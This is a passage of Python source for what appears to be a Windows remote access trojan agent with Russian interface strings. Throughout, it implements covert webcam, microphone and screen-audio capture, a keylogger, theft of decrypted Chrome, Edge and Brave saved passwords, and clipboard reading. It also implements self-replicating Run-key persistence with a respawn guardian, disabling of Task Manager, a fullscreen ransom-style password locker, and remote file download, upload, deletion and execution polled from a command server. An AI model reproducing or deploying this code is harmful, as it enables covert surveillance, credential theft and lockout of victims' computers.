            buf = io.BytesIO()
            img.save(buf, format="JPEG", quality=52, optimize=True)
            b64_jpg = base64.b64encode(buf.getvalue()).decode("ascii")
            send_telem("WEBCAM_FRAME", "data:image/jpeg;base64," + b64_jpg)
        except Exception:
            pass
        time.sleep(0.14)


def find_loopback_device():
    if sd is None:
        return None
    try:
        devices = sd.query_devices()
        hostapis = sd.query_hostapis()
        wasapi_idx = None
        for idx, ha in enumerate(hostapis):
            if "WASAPI" in str(ha.get("name", "")).upper():
                wasapi_idx = idx
                break
        for idx, dev in enumerate(devices):
            name = str(dev.get("name", "")).lower()
            is_loop = bool(dev.get("is_loopback")) or ("loopback" in name) or ("стерео микшер" in name) or ("stereo mix" in name)
            if wasapi_idx is not None and dev.get("hostapi") == wasapi_idx and is_loop and dev.get("max_input_channels", 0) > 0:
                return idx
        for idx, dev in enumerate(devices):
            name = str(dev.get("name", "")).lower()
            if ("loopback" in name or "стерео микшер" in name or "stereo mix" in name) and dev.get("max_input_channels", 0) > 0:
                return idx
    except Exception:
        pass
    return None


def audio_stream_loop():
    global AUDIO_PC_ACTIVE, AUDIO_MIC_ACTIVE
    sr = 16000
    block_sec = 0.35
    frames = int(sr * block_sec)
    notified_missing = False
    notified_loopback = False

    while not AUDIO_STOP.is_set():
        if not AUDIO_PC_ACTIVE and not AUDIO_MIC_ACTIVE:
            notified_missing = False
            notified_loopback = False
            time.sleep(0.2)
            continue

        if sd is None or np is None:
            if not notified_missing:
                send_telem("LOG", "Звук/микрофон: установите sounddevice и numpy на ПК.")
                notified_missing = True
            AUDIO_PC_ACTIVE = False
            AUDIO_MIC_ACTIVE = False
            continue

        try:
            if AUDIO_MIC_ACTIVE:
                mic_dev = sd.default.device[0] if isinstance(sd.default.device, (list, tuple)) else None
                rec = sd.rec(frames, samplerate=sr, channels=1, dtype="int16", device=mic_dev)
                sd.wait()
                pcm_b64 = base64.b64encode(rec.tobytes()).decode("ascii")
                send_telem("AUDIO_MIC", {"sr": sr, "pcm16": pcm_b64})

            if AUDIO_PC_ACTIVE:
                loop_dev = find_loopback_device()
                if loop_dev is not None:
                    dev_info = sd.query_devices(loop_dev)
                    dev_sr = int(dev_info.get("default_samplerate") or sr)
                    dev_ch = max(1, min(2, int(dev_info.get("max_input_channels") or 1)))
                    rec_frames = int(dev_sr * block_sec)
                    rec_pc = sd.rec(rec_frames, samplerate=dev_sr, channels=dev_ch, dtype="int16", device=loop_dev)
                    sd.wait()
                    mono = rec_pc.reshape(-1, dev_ch).mean(axis=1).astype("int16")
                    pcm_pc_b64 = base64.b64encode(mono.tobytes()).decode("ascii")
                    send_telem("AUDIO_PC", {"sr": dev_sr, "pcm16": pcm_pc_b64})
                else:
                    if not notified_loopback:
                        send_telem("LOG", "Звук ПК: не найдено loopback-устройство / Стерео микшер в Windows.")
                        notified_loopback = True
                    AUDIO_PC_ACTIVE = False
        except Exception as e:
            if not notified_loopback:
                send_telem("LOG", f"Ошибка захвата звука: {e}")
                notified_loopback = True
            time.sleep(0.25)


def run_cmd_oem(args, timeout=20):
    p = subprocess.run(
        args,
        capture_output=True,
        timeout=timeout,
        creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0
    )
    raw = p.stdout or p.stderr or b""
    try:
        return raw.decode("cp866", errors="replace").strip()
    except Exception:
        return raw.decode("utf-8", errors="replace").strip()


def run_ps(cmd, timeout=20):
    p = subprocess.run(
        ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", cmd],
        capture_output=True,
        timeout=timeout,
        creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0
    )
    raw = p.stdout or p.stderr or b""
    return raw.decode("cp866", errors="replace").strip()


def get_sys_info():
    cpu = platform.processor() or os.environ.get("PROCESSOR_IDENTIFIER", "CPU")
    cores = os.cpu_count() or 1
    ram_txt = ""
    if psutil:
        vm = psutil.virtual_memory()
        ram_txt = f"RAM: {round(vm.used / (1024**3), 1)} / {round(vm.total / (1024**3), 1)} ГБ ({vm.percent}%)"
    active_win = run_ps("""
Add-Type -TypeDefinition 'using System; using System.Runtime.InteropServices; using System.Text; public class WinAct { [DllImport("user32.dll")] public static extern IntPtr GetForegroundWindow(); [DllImport("user32.dll")] public static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count); }'
$h = [WinAct]::GetForegroundWindow()
$sb = New-Object System.Text.StringBuilder 512
[void][WinAct]::GetWindowText($h, $sb, 512)
$sb.ToString()
""")
    ip_line = run_cmd_oem(["ipconfig"])
    ipv4s = []
    for line in ip_line.splitlines():
        if "IPv4" in line or "IPv4 Address" in line:
            ipv4s.append(line.strip())
    return "\\n".join([
        f"ПК: {platform.node()} ({os.environ.get('USERNAME', 'user')})",
        f"ОС: {platform.system()} {platform.release()} ({platform.version()})",
        f"CPU: {cpu} ({cores} потоков)",
        ram_txt,
        f"Активное окно: {active_win or '-'}",
        "IPv4:",
        *(ipv4s or ["не найдено"])
    ])


def get_clipboard_text():
    out = run_ps("Get-Clipboard -Raw")
    return out if out else "(буфер обмена пуст)"


def set_clipboard_text(text):
    safe = str(text or "").replace("'", "''")
    run_ps(f"Set-Clipboard -Value '{safe}'")
    send_telem("LOG", "Текст записан в буфер обмена ПК.")


def power_action(mode):
    if mode == "SHUTDOWN":
        subprocess.run(["shutdown", "/s", "/t", "0"], creationflags=subprocess.CREATE_NO_WINDOW, check=False)
    elif mode == "RESTART":
        subprocess.run(["shutdown", "/r", "/t", "0"], creationflags=subprocess.CREATE_NO_WINDOW, check=False)
    elif mode == "SLEEP":
        run_ps("Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.Application]::SetSuspendState('Suspend', $false, $false)")
    elif mode == "LOCK":
        ctypes.windll.user32.LockWorkStation()


def apply_taskmgr_registry(disabled):
    sys_key = r"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System"
    for root in (winreg.HKEY_CURRENT_USER, winreg.HKEY_LOCAL_MACHINE):
        try:
            with winreg.CreateKey(root, sys_key) as k:
                winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1 if disabled else 0)
        except Exception:
            pass


def kill_taskmgr_now():
    try:
        subprocess.run(["taskkill", "/F", "/IM", "Taskmgr.exe"], creationflags=subprocess.CREATE_NO_WINDOW, check=False)
    except Exception:
        pass


def set_taskmgr_disabled(disabled):
    apply_taskmgr_registry(disabled)
    if disabled:
        kill_taskmgr_now()


def taskmgr_guard_loop():
    while True:
        try:
            if TASKMGR_LOCKED or LOCKER_ACTIVE:
                apply_taskmgr_registry(True)
                kill_taskmgr_now()
        except Exception:
            pass
        time.sleep(0.5)


def get_processes(mode="ALL_PROCS"):
    items = []
    if psutil:
        for proc in psutil.process_iter(["pid", "name", "memory_info"]):
            try:
                info = proc.info
                name = info.get("name") or "unknown"
                pid = info.get("pid")
                rss = info.get("memory_info").rss if info.get("memory_info") else 0
                if mode == "NET_PROCS":
                    try:
                        conns = proc.connections(kind="inet")
                        if not conns:
                            continue
                        ports = ",".join({str(c.laddr.port) for c in conns if c.laddr})
                        name = f"{name} (TCP {ports or 'INET'})"
                    except Exception:
                        continue
                items.append({"name": name, "pid": pid, "rss": rss})
            except Exception:
                continue
        if mode == "TOP_PROCS":
            items.sort(key=lambda x: x["rss"], reverse=True)
            items = items[:25]
        else:
            items = items[:120]
        return [{"name": x["name"], "pid": x["pid"]} for x in items]

    out = run_cmd_oem(["tasklist", "/FO", "CSV", "/NH"])
    for line in out.splitlines()[:80]:
        parts = [p.strip('"') for p in line.split('","')]
        if len(parts) >= 2 and parts[1].isdigit():
            items.append({"name": parts[0], "pid": int(parts[1])})
    return items


def kill_process(pid, name=""):
    try:
        if pid:
            subprocess.run(["taskkill", "/F", "/PID", str(int(pid))], creationflags=subprocess.CREATE_NO_WINDOW, check=False)
        elif name:
            subprocess.run(["taskkill", "/F", "/IM", str(name)], creationflags=subprocess.CREATE_NO_WINDOW, check=False)
    except Exception:
        pass


def get_replica_paths():
    cur_exe = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(__file__)
    exe_name = os.path.basename(cur_exe)
    dirs = [
        os.path.join(os.environ.get("PROGRAMDATA", r"C:\\ProgramData"), "WorkerGuard"),
        os.path.join(os.environ.get("TEMP", r"C:\\Temp"), "WorkerGuard"),
        os.path.join(os.environ.get("APPDATA", r"C:\\Users\\Public"), "WorkerGuard"),
        os.path.join(os.environ.get("LOCALAPPDATA", r"C:\\Users\\Public"), "WorkerGuard"),
        os.path.join(r"C:\\Users\\Public", "WorkerGuard"),
    ]
    return cur_exe, [os.path.join(d, exe_name) for d in dirs]


def set_persistence(enabled):
    global IMMORTAL_ACTIVE
    IMMORTAL_ACTIVE = bool(enabled)
    run_key = r"Software\\Microsoft\\Windows\\CurrentVersion\\Run"
    app_name = "WorkerAgent_" + BUILD_KEY.replace(" ", "_")
    cur_exe, replicas = get_replica_paths()

    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, run_key, 0, winreg.KEY_SET_VALUE) as k:
            if enabled:
                primary_target = cur_exe
                for idx, rp in enumerate(replicas):
                    try:
                        os.makedirs(os.path.dirname(rp), exist_ok=True)
                        if getattr(sys, "frozen", False) and os.path.abspath(cur_exe).lower() != os.path.abspath(rp).lower():
                            shutil.copy2(cur_exe, rp)
                        if idx == 0:
                            primary_target = rp
                    except Exception:
                        continue
                winreg.SetValueEx(k, app_name, 0, winreg.REG_SZ, f'"{primary_target}"')
            else:
                try:
                    winreg.DeleteValue(k, app_name)
                except FileNotFoundError:
                    pass
    except Exception as e:
        send_telem("LOG", f"Persistence error: {e}")


def guardian_loop():
    while True:
        try:
            if IMMORTAL_ACTIVE and getattr(sys, "frozen", False):
                cur_exe, replicas = get_replica_paths()
                existing = []
                for rp in replicas:
                    d = os.path.dirname(rp)
                    os.makedirs(d, exist_ok=True)
                    if not os.path.exists(rp):
                        try:
                            shutil.copy2(cur_exe, rp)
                        except Exception:
                            pass
                    if os.path.exists(rp):
                        existing.append(rp)

                primary_ok = False
                if psutil:
                    cur_name = os.path.basename(cur_exe).lower()
                    for proc in psutil.process_iter(["name", "exe"]):
                        try:
                            if (proc.info.get("name") or "").lower() == cur_name:
                                primary_ok = True
                                break
                        except Exception:
                            pass
                if not primary_ok and len(existing) >= 2:
                    second_path = existing[1]
                    if os.path.abspath(cur_exe).lower() != os.path.abspath(second_path).lower():
                        subprocess.Popen([second_path], creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS)
        except Exception:
            pass
        time.sleep(3)


def rotate_screen(deg):
    ps = f"""
$code = @'
using System;
using System.Runtime.InteropServices;
public class Disp {{
  [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Ansi)]
  public struct DEVMODE {{
    [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string dmDeviceName;
    public short dmSpecVersion; public short dmDriverVersion; public short dmSize; public short dmDriverExtra;
    public int dmFields; public int dmPositionX; public int dmPositionY; public int dmDisplayOrientation;
    public int dmDisplayFixedOutput; public short dmColor; public short dmDuplex; public short dmYResolution;
    public short dmTTOption; public short dmCollate;
    [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string dmFormName;
    public short dmLogPixels; public int dmBitsPerPel; public int dmPelsWidth; public int dmPelsHeight;
    public int dmDisplayFlags; public int dmDisplayFrequency;
  }}
  [DllImport("user32.dll")] public static extern int EnumDisplaySettings(string lpszDeviceName, int iModeNum, ref DEVMODE lpDevMode);
  [DllImport("user32.dll")] public static extern int ChangeDisplaySettings(ref DEVMODE lpDevMode, int dwFlags);
}}
'@
Add-Type -TypeDefinition $code
$dm = New-Object Disp+DEVMODE
$dm.dmSize = [System.Runtime.InteropServices.Marshal]::SizeOf($dm)
[void][Disp]::EnumDisplaySettings($null, -1, [ref]$dm)
$orient = switch ({int(deg)}) {{ 90 {{ 1 }} 180 {{ 2 }} 270 {{ 3 }} default {{ 0 }} }}
$dm.dmFields = 0x00000080
$dm.dmDisplayOrientation = $orient
[void][Disp]::ChangeDisplaySettings([ref]$dm, 0)
"""
    run_ps(ps)


def invert_screen(sec):
    ps = f"""
$code = @'
using System;
using System.Runtime.InteropServices;
public class Inv {{
  [DllImport("user32.dll")] public static extern IntPtr GetDC(IntPtr hWnd);
  [DllImport("user32.dll")] public static extern int ReleaseDC(IntPtr hWnd, IntPtr hDC);
  [DllImport("gdi32.dll")] public static extern bool PatBlt(IntPtr hdc, int nXLeft, int nYLeft, int nWidth, int nHeight, uint dwRop);
}}
'@
Add-Type -TypeDefinition $code
$end = (Get-Date).AddSeconds({max(1, int(sec))})
while ((Get-Date) -lt $end) {{
  $hdc = [Inv]::GetDC([IntPtr]::Zero)
  [void][Inv]::PatBlt($hdc, 0, 0, 3840, 2160, 0x00550009)
  [void][Inv]::ReleaseDC([IntPtr]::Zero, $hdc)
  Start-Sleep -Milliseconds 120
}}
$hdc2 = [Inv]::GetDC([IntPtr]::Zero)
[void][Inv]::PatBlt($hdc2, 0, 0, 3840, 2160, 0x00550009)
[void][Inv]::ReleaseDC([IntPtr]::Zero, $hdc2)
"""
    threading.Thread(target=lambda: run_ps(ps, timeout=max(30, int(sec) + 15)), daemon=True).start()


def shake_screen(sec):
    def _worker():
        end_t = time.time() + max(1, int(sec))
        offsets = [(24, 16), (-24, -16), (24, -16), (-24, 16)]
        idx = 0
        while time.time() < end_t:
            dx, dy = offsets[idx % len(offsets)]
            idx += 1
            try:
                ctypes.windll.user32.mouse_event(0x0001, dx, dy, 0, 0)
            except Exception:
                pass
            time.sleep(0.04)
    threading.Thread(target=_worker, daemon=True).start()


def set_monitor_power(off_mode):
    state = 2 if off_mode else -1
    ps = f"""
Add-Type -TypeDefinition 'using System; using System.Runtime.InteropServices; public class Mon {{ [DllImport("user32.dll")] public static extern IntPtr SendMessage(IntPtr hWnd, int Msg, IntPtr wParam, IntPtr lParam); }}'
[void][Mon]::SendMessage([IntPtr]0xffff, 0x0112, [IntPtr]0xf170, [IntPtr]{state})
"""
    threading.Thread(target=lambda: run_ps(ps, timeout=20), daemon=True).start()


def open_locker(text, password):
    global LOCKER_WIN, LOCKER_PASS, LOCKER_ACTIVE
    LOCKER_PASS = password or ""
    LOCKER_ACTIVE = True
    apply_taskmgr_registry(True)
    kill_taskmgr_now()

    def _ui():
        global LOCKER_WIN, LOCKER_ACTIVE
        close_locker(unlock_taskmgr=False)
        root = tk.Tk()
        LOCKER_WIN = root
        root.title("System Lock")
        sw = root.winfo_screenwidth()
        sh = root.winfo_screenheight()
        root.geometry(f"{sw}x{sh}+0+0")
        root.attributes("-fullscreen", True)
        root.attributes("-topmost", True)
        root.overrideredirect(True)
        root.configure(bg="#0b0d10")
        root.protocol("WM_DELETE_WINDOW", lambda: None)

        warn_lbl = tk.Label(root, text="", fg="#ff8b8f", bg="#0b0d10", font=("Segoe UI", 15, "bold"))
        warn_lbl.pack(pady=(36, 0))

        def _block_notice():
            warn_lbl.config(text="Обход не доступен для тебя")
            root.attributes("-topmost", True)
            root.lift()
            root.focus_force()

        lbl = tk.Label(root, text=text or "Заблокировано", fg="#e6ebf2", bg="#0b0d10", font=("Segoe UI", 24, "bold"), wraplength=max(400, sw - 120))
        lbl.pack(expand=True)

        entry = None
        if LOCKER_PASS:
            entry = tk.Entry(root, show="*", font=("Segoe UI", 14), width=28)
            entry.pack(pady=10)
            msg = tk.Label(root, text="", fg="#e5484d", bg="#0b0d10", font=("Segoe UI", 12))
            msg.pack()

            def _check(event=None):
                if entry.get() == LOCKER_PASS:
                    close_locker(unlock_taskmgr=True)
                else:
                    msg.config(text="Неверный пароль")

            btn = tk.Button(root, text="Разблокировать", command=_check, font=("Segoe UI", 12))
            btn.pack(pady=8)
            entry.bind("<Return>", _check)

        def _on_key(event):
            ks = event.keysym
            if ks in ("Alt_L", "Alt_R", "Super_L", "Super_R", "Win_L", "Win_R", "Escape", "Tab", "F4"):
                _block_notice()
                return "break"
            if (event.state & 0x0008) or (event.state & 0x0004):
                _block_notice()
                return "break"

        root.bind_all("<KeyPress>", _on_key)
        root.bind_all("<Alt_L>", lambda e: (_block_notice(), "break")[1])
        root.bind_all("<Alt_R>", lambda e: (_block_notice(), "break")[1])
        root.bind_all("<Super_L>", lambda e: (_block_notice(), "break")[1])
        root.bind_all("<Super_R>", lambda e: (_block_notice(), "break")[1])

        def _keep_topmost():
            if not LOCKER_ACTIVE or LOCKER_WIN is not root:
                return
            try:
                root.attributes("-topmost", True)
                root.lift()
                if entry is not None and root.focus_get() is None:
                    entry.focus_set()
                root.after(150, _keep_topmost)
            except Exception:
                pass

        root.after(150, _keep_topmost)
        root.mainloop()

    threading.Thread(target=_ui, daemon=True).start()


def close_locker(unlock_taskmgr=True):
    global LOCKER_WIN, LOCKER_ACTIVE
    LOCKER_ACTIVE = False
    if unlock_taskmgr:
        apply_taskmgr_registry(TASKMGR_LOCKED)
    if LOCKER_WIN is not None:
        try:
            LOCKER_WIN.after(0, LOCKER_WIN.destroy)
        except Exception:
            pass
        LOCKER_WIN = None


def list_fs_path(target_path=""):
    p = (target_path or "").strip()
    if not p:
        drives = []
        for letter in string.ascii_uppercase:
            d = f"{letter}:\\\\"
            if os.path.exists(d):
                drives.append({"name": f"{letter}:", "path": d, "is_dir": True, "size": 0})
        return {"path": "", "parent": "", "entries": drives}

    norm = os.path.abspath(p)
    if not os.path.exists(norm):
        return {"path": norm, "parent": os.path.dirname(norm), "entries": [], "error": "Путь не найден"}
    if not os.path.isdir(norm):
        norm = os.path.dirname(norm)

    parent = os.path.dirname(norm)
    if parent == norm:
        parent = ""

    entries = []
    try:
        with os.scandir(norm) as it:
            for item in it:
                try:
                    is_d = item.is_dir(follow_symlinks=False)
                    sz = 0 if is_d else item.stat(follow_symlinks=False).st_size
                    entries.append({
                        "name": item.name,
                        "path": item.path,
                        "is_dir": is_d,
                        "size": sz
                    })
                except Exception:
                    continue
    except Exception as e:
        return {"path": norm, "parent": parent, "entries": [], "error": str(e)}

    entries.sort(key=lambda x: (not x["is_dir"], x["name"].lower()))
    return {"path": norm, "parent": parent, "entries": entries[:300]}


def upload_to_folder(folder_path="", file_name="", b64_content=""):
    try:
        if not b64_content or not file_name:
            send_telem("LOG", "Загрузка файла: выберите файл и папку.")
            return
        safe_n = os.path.basename(file_name)
        target_dir = os.path.abspath(folder_path or os.environ.get("TEMP", r"C:\\Temp"))
        if not os.path.isdir(target_dir):
            target_dir = os.path.dirname(target_dir)
        os.makedirs(target_dir, exist_ok=True)
        out_path = os.path.join(target_dir, safe_n)
        with open(out_path, "wb") as f:
            f.write(base64.b64decode(b64_content))
        send_telem("LOG", f"Файл загружен на ПК: {out_path}")
        send_telem("FS_LIST", list_fs_path(target_dir))
    except Exception as e:
        send_telem("LOG", f"Ошибка загрузки файла: {e}")


def preview_text_file(entry_path):
    try:
        p = os.path.abspath(entry_path or "")
        if not p or not os.path.isfile(p):
            send_telem("TEXT_PREVIEW", {"path": p, "error": "Файл не найден"})
            return
        sz = os.path.getsize(p)
        if sz > 512 * 1024:
            send_telem("TEXT_PREVIEW", {"path": p, "error": "Файл слишком большой для предпросмотра (>512 КБ)"})
            return
        with open(p, "rb") as f:
            raw = f.read()
        for enc in ("utf-8", "cp1251", "cp866"):
            try:
                txt = raw.decode(enc)
                send_telem("TEXT_PREVIEW", {"path": p, "text": txt})
                return
            except Exception:
                continue
        send_telem("TEXT_PREVIEW", {"path": p, "text": raw.decode("utf-8", errors="replace")})
    except Exception as e:
        send_telem("TEXT_PREVIEW", {"path": entry_path, "error": str(e)})


def open_remote_file(file_path="", file_name="", b64_content=""):
    try:
        target = (file_path or "").strip()
        if b64_content and file_name:
            safe_n = os.path.basename(file_name)
            drop_dir = os.path.join(os.environ.get("TEMP", r"C:\\Temp"), "WorkerOpen")
            os.makedirs(drop_dir, exist_ok=True)
            target = os.path.join(drop_dir, safe_n)
            with open(target, "wb") as f:
                f.write(base64.b64decode(b64_content))
        if not target or not os.path.exists(target):
            send_telem("LOG", f"Файл не найден: {target}")
            return

        if target.lower().endswith(".py"):
            subprocess.Popen(["python", target], creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0)
        else:
            os.startfile(target)
        send_telem("LOG", f"Открыт файл на ПК: {target}")
    except Exception as e:
        send_telem("LOG", f"Ошибка открытия файла: {e}")


def zip_dir_to_temp(dir_path):
    base_name = os.path.basename(dir_path.rstrip("\\\\/")) or "folder"
    tmp_zip = os.path.join(os.environ.get("TEMP", r"C:\\Temp"), f"dl_{base_name}_{int(time.time())}")
    archive_path = shutil.make_archive(tmp_zip, "zip", dir_path)
    return archive_path, f"{base_name}.zip"


def download_remote_entry(entry_path):
    try:
        p = os.path.abspath(entry_path or "")
        if not p or not os.path.exists(p):
            send_telem("LOG", f"Объект не найден: {p}")
            return

        cleanup_path = None
        if os.path.isdir(p):
            p, out_name = zip_dir_to_temp(p)
            cleanup_path = p
        else:
            out_name = os.path.basename(p)

        try:
            sz = os.path.getsize(p)
            if sz > 20 * 1024 * 1024:
                send_telem("LOG", f"Объект слишком большой (>20 МБ): {out_name}")
                return
            with open(p, "rb") as f:
                raw = f.read()
            send_telem("FILE_DOWNLOAD", {
                "name": out_name,
                "b64": base64.b64encode(raw).decode("ascii")
            })
        finally:
            if cleanup_path and os.path.exists(cleanup_path):
                try:
                    os.remove(cleanup_path)
                except Exception:
                    pass
    except Exception as e:
        send_telem("LOG", f"Ошибка скачивания: {e}")


def delete_remote_entry(entry_path, current_dir=""):
    try:
        p = os.path.abspath(entry_path or "")
        if not p or not os.path.exists(p):
            send_telem("LOG", f"Объект не найден: {p}")
            return
        if os.path.isdir(p):
            shutil.rmtree(p, ignore_errors=True)
        else:
            os.remove(p)
        send_telem("LOG", f"Удалено на ПК: {p}")
        send_telem("FS_LIST", list_fs_path(current_dir))
    except Exception as e:
        send_telem("LOG", f"Ошибка удаления: {e}")


def extract_chromium_passwords():
    rows = []
    local_app = os.environ.get("LOCALAPPDATA", "")
    browsers = [
        ("Chrome", os.path.join(local_app, r"Google\\Chrome\\User Data\\Default\\Login Data")),
        ("Edge", os.path.join(local_app, r"Microsoft\\Edge\\User Data\\Default\\Login Data")),
        ("Brave", os.path.join(local_app, r"BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data")),
    ]
    for b_name, db_path in browsers:
        if not os.path.exists(db_path):
            continue
        tmp_db = os.path.join(os.environ.get("TEMP", r"C:\\Temp"), f"tmp_login_{b_name}.sqlite")
        try:
            shutil.copy2(db_path, tmp_db)
            conn = sqlite3.connect(tmp_db)
            cur = conn.cursor()
            cur.execute("SELECT origin_url, username_value, password_value FROM logins")
            for url, user, enc_pass in cur.fetchall():
                if not url and not user:
                    continue
                pwd = ""
                if enc_pass and win32crypt:
                    try:
                        pwd = win32crypt.CryptUnprotectData(enc_pass, None, None, None, 0)[1].decode("utf-8", errors="ignore")
                    except Exception:
                        pwd = base64.b64encode(enc_pass[:24]).decode("ascii", errors="ignore") + "..."
                rows.append({"browser": b_name, "url": url or "-", "user": user or "-", "pass": pwd or "-"})
            conn.close()
        except Exception:
            pass
        finally:
            if os.path.exists(tmp_db):
                try:
                    os.remove(tmp_db)
                except Exception:
                    pass
    return rows


def on_key_press(key):
    if not KL_ENABLED:
        return
    try:
        ch = key.char if hasattr(key, "char") and key.char else f"[{str(key).replace('Key.', '')}]"
    except Exception:
        ch = "[KEY]"
    with KL_LOCK:
        KL_BUFFER.append(ch)
        if len(KL_BUFFER) >= 10:
            chunk = "".join(KL_BUFFER)
            KL_BUFFER.clear()
            send_telem("KEYLOG", chunk)


if pynput_kb:
    pynput_kb.Listener(on_press=on_key_press, daemon=True).start()


def handle_exec(action, payload):
    global KL_ENABLED, STREAM_ACTIVE, STREAM_MONITOR, STREAM_QUALITY, STREAM_FPS, STREAM_ONE_SHOT
    global CAM_ACTIVE, AUDIO_PC_ACTIVE, AUDIO_MIC_ACTIVE, TASKMGR_LOCKED, PC_CTRL_ENABLED
    p = payload or {}

    if action == "START_SCREEN":
        STREAM_ACTIVE = True
    elif action == "STOP_SCREEN":
        STREAM_ACTIVE = False
    elif action == "SET_WALLPAPER":
        set_wallpaper_from_b64(p.get("name", "wallpaper.jpg"), p.get("b64", ""))
    elif action == "PLAY_VIDEO_AUDIO":
        play_video_audio_from_b64(
            p.get("name", "video.mp4"),
            p.get("b64", ""),
            p.get("count", 1)
        )
    elif action == "SET_VOLUME":
        set_pc_volume(p.get("level", 50), p.get("mute"))
    elif action == "GET_VOLUME":
        get_pc_volume()
    elif action == "POPUP_ALERT":
        trigger_popup_alert(
            p.get("kind", "error"),
            p.get("title", "Ошибка"),
            p.get("text", ""),
            p.get("count", 1)
        )
    elif action == "SPEAK_TEXT":
        speak_text_loop(p.get("text", ""), p.get("count", 1))
    elif action == "PLAY_SOUND":
        play_system_sound_loop(p.get("sound", "error"), p.get("count", 1))
    elif action == "SCREEN_CFG":
        if "monitor" in p:
            STREAM_MONITOR = max(1, int(p.get("monitor") or 1))
        if "quality" in p:
            STREAM_QUALITY = max(20, min(90, int(p.get("quality") or 50)))
        if "fps" in p:
            STREAM_FPS = max(1, min(15, int(p.get("fps") or 6)))
    elif action == "SNAPSHOT":
        STREAM_ONE_SHOT = True
    elif action == "WEBCAM_ON":
        CAM_ACTIVE = True
    elif action == "WEBCAM_OFF":
        CAM_ACTIVE = False
    elif action == "AUDIO_PC_ON":
        AUDIO_PC_ACTIVE = True
    elif action == "AUDIO_PC_OFF":
        AUDIO_PC_ACTIVE = False
    elif action == "AUDIO_MIC_ON":
        AUDIO_MIC_ACTIVE = True
    elif action == "AUDIO_MIC_OFF":
        AUDIO_MIC_ACTIVE = False
    elif action == "PC_CTRL":
        PC_CTRL_ENABLED = bool(p.get("enabled"))
        if not PC_CTRL_ENABLED:
            set_local_input_blocked(False)
    elif action == "BLOCK_INPUT":
        set_local_input_blocked(bool(p.get("blocked")))
    elif action == "MOUSE_MOVE":
        if PC_CTRL_ENABLED:
            move_mouse_norm(p.get("x", 0.5), p.get("y", 0.5))
    elif action == "MOUSE_CLICK":
        if PC_CTRL_ENABLED:
            click_mouse_norm(p.get("x"), p.get("y"), p.get("button", "left"))
    elif action == "MOUSE_RIGHT":
        if PC_CTRL_ENABLED:
            click_mouse_norm(p.get("x"), p.get("y"), "right")
    elif action == "MOUSE_SCROLL":
        if PC_CTRL_ENABLED:
            scroll_mouse_delta(p.get("deltaY", 0))
    elif action == "KEY_PRESS":
        if PC_CTRL_ENABLED:
            press_key_payload(p)
    elif action == "TYPE_TEXT":
        if PC_CTRL_ENABLED:
            type_text_payload(p.get("text", ""))
    elif action == "SYS_INFO":
        send_telem("SYS_INFO", get_sys_info())
    elif action == "CLIP_GET":
        send_telem("CLIP_TEXT", get_clipboard_text())
    elif action == "CLIP_SET":
        set_clipboard_text(p.get("text", ""))
    elif action == "POWER_CMD":
        power_action(str(p.get("mode") or ""))
    elif action == "DISABLE_TASKMGR":
        TASKMGR_LOCKED = bool(p.get("disabled", True))
        set_taskmgr_disabled(TASKMGR_LOCKED)
    elif action in ("TOP_PROCS", "ALL_PROCS", "NET_PROCS"):
        send_telem("PROCESSES", get_processes(action))
    elif action == "KILL_PROC":
        kill_process(p.get("pid"), p.get("name", ""))
    elif action == "IPCONFIG":
        send_telem("IPCONFIG", run_cmd_oem(["ipconfig", "/all"]))
    elif action == "ROTATE":
        rotate_screen(p.get("deg", 0))
    elif action == "INVERT_SCREEN":
        invert_screen(p.get("sec", 5))
    elif action == "SHAKE":
        shake_screen(p.get("sec", 5))
    elif action == "MONITOR_OFF":
        set_monitor_power(bool(p.get("off", True)))
    elif action == "LOCKER_ON":
        open_locker(p.get("text", "Заблокировано"), p.get("password", ""))
    elif action == "LOCKER_OFF":
        close_locker(unlock_taskmgr=True)
    elif action == "IMMORTAL":
        set_persistence(bool(p.get("enabled")))
    elif action == "OPEN_FILE":
        open_remote_file(p.get("path", ""), p.get("name", ""), p.get("b64", ""))
    elif action == "FS_UPLOAD":
        upload_to_folder(p.get("dir", ""), p.get("name", ""), p.get("b64", ""))
    elif action == "FS_PREVIEW":
        preview_text_file(p.get("path", ""))
    elif action == "FS_LIST":
        send_telem("FS_LIST", list_fs_path(p.get("path", "")))
    elif action == "FS_DOWNLOAD":
        download_remote_entry(p.get("path", ""))
    elif action == "FS_DELETE":
        delete_remote_entry(p.get("path", ""), p.get("currentDir", ""))
    elif action == "KL_ON":
        KL_ENABLED = True
    elif action == "KL_OFF":
        KL_ENABLED = False
        with KL_LOCK:
            if KL_BUFFER:
                send_telem("KEYLOG", "".join(KL_BUFFER))
                KL_BUFFER.clear()
    elif action == "GET_PASS":
        send_telem("PASSWORDS", extract_chromium_passwords())
    elif action == "KILL_RAT":
        set_local_input_blocked(False)
        STREAM_ACTIVE = False
        CAM_ACTIVE = False
        AUDIO_PC_ACTIVE = False
        AUDIO_MIC_ACTIVE = False
        STREAM_STOP.set()
        CAM_STOP.set()
        AUDIO_STOP.set()
        TASKMGR_LOCKED = False
        set_taskmgr_disabled(False)
        set_persistence(False)
        close_locker(unlock_taskmgr=False)
        try:
            http_post_json("/api/agent/offline", {
                "login": ACCOUNT_LOGIN,
                "password": ACCOUNT_PASSWORD,
                "deviceId": DEVICE_ID
            }, timeout=3)
        except Exception:
            pass
        os._exit(0)


def poll_loop():
    pc_title = f"{platform.node()} ({os.environ.get('USERNAME', 'user')})"
    while True:
        try:
            res = http_post_json("/api/agent/poll", {
                "login": ACCOUNT_LOGIN,
                "password": ACCOUNT_PASSWORD,
                "deviceId": DEVICE_ID,
                "name": pc_title,
                "key": BUILD_KEY,
                "osName": platform.system()
            }, timeout=5)
            cmds = res.get("commands") or []
            for cmd in cmds:
                if isinstance(cmd, dict):
